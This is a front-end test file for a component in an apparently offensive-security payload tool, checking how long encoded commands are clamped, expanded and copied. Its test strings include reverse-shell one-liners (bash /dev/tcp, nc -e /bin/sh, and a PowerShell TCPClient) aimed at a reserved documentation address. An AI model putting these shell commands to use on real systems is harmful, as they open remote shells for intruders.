import { render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, describe, expect, it, vi } from "vitest";
import { encodePs } from "../../../engines/payloads/encodePs";
import { isEncoded } from "../../../engines/payloads/encoded";
import { PayloadCommand } from "../../../features/payloads/PayloadCommand/PayloadCommand";

// Synthetic: an RFC 5737 address in a made-up PowerShell one-liner.
const LONG = encodePs(`$c = New-Object System.Net.Sockets.TCPClient("192.0.2.10",443); ${"$x = 1; ".repeat(30)}`).text;

/** jsdom lays nothing out: give the clamped text the height it would have, against its 80px clamp. */
const textHeight = (px: number) => {
  vi.spyOn(HTMLElement.prototype, "scrollHeight", "get").mockReturnValue(px);
  vi.spyOn(HTMLElement.prototype, "clientHeight", "get").mockReturnValue(Math.min(px, 80));
};
afterEach(() => vi.restoreAllMocks());

describe("a long encoded payload (design spec §5.5, Long payloads)", () => {
  it("tells an encoded blob from a readable command, raw or URL-encoded", () => {
    expect(isEncoded(LONG)).toBe(true);
    expect(isEncoded(LONG.replaceAll("+", "%2B").replaceAll("=", "%3D"))).toBe(true);
    expect(isEncoded("bash -c 'bash -i >& /dev/tcp/192.0.2.10/443 0>&1'")).toBe(false);
    expect(isEncoded("cat /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt")).toBe(false);
  });

  it("shows 4 lines with the count, and Copy still takes all of it", async () => {
    textHeight(620);
    const user = userEvent.setup();
    render(<PayloadCommand text={LONG} name="Payload" copyLabel="Copy payload" />);
    expect(screen.getByRole("group", { name: "Command: Payload" })).toHaveClass("command-block__text--clamped", "command-block__text--faded");
    expect(screen.getByText(`Base64 shortened here: Copy takes all ${LONG.length.toLocaleString("en-US")} characters.`)).toBeInTheDocument();
    await user.click(screen.getByRole("button", { name: "Copy payload" }));
    expect(await navigator.clipboard.readText()).toBe(LONG);
  });

  it("Show all opens it in place", async () => {
    textHeight(620);
    const user = userEvent.setup();
    render(<PayloadCommand text={LONG} name="Payload" />);
    await user.click(screen.getByRole("button", { name: "Show all" }));
    expect(screen.getByRole("group", { name: "Command: Payload" })).not.toHaveClass("command-block__text--clamped");
    expect(screen.queryByText(/Base64 shortened here/)).not.toBeInTheDocument();
  });

  it("a blob that fits in 4 lines has no fade, no note and no Show all", () => {
    textHeight(60);
    render(<PayloadCommand text={encodePs("whoami /all").text} name="Payload" />);
    expect(screen.getByRole("group", { name: "Command: Payload" })).not.toHaveClass("command-block__text--faded");
    expect(screen.queryByText(/Base64 shortened here/)).not.toBeInTheDocument();
    expect(screen.queryByRole("button", { name: "Show all" })).not.toBeInTheDocument();
  });

  it("a readable command wraps whole", () => {
    render(<PayloadCommand text="nc -e /bin/sh 192.0.2.10 443" name="Payload" />);
    expect(screen.getByRole("group", { name: "Command: Payload" })).not.toHaveClass("command-block__text--clamped");
    expect(screen.queryByRole("button", { name: "Show all" })).not.toBeInTheDocument();
  });
});
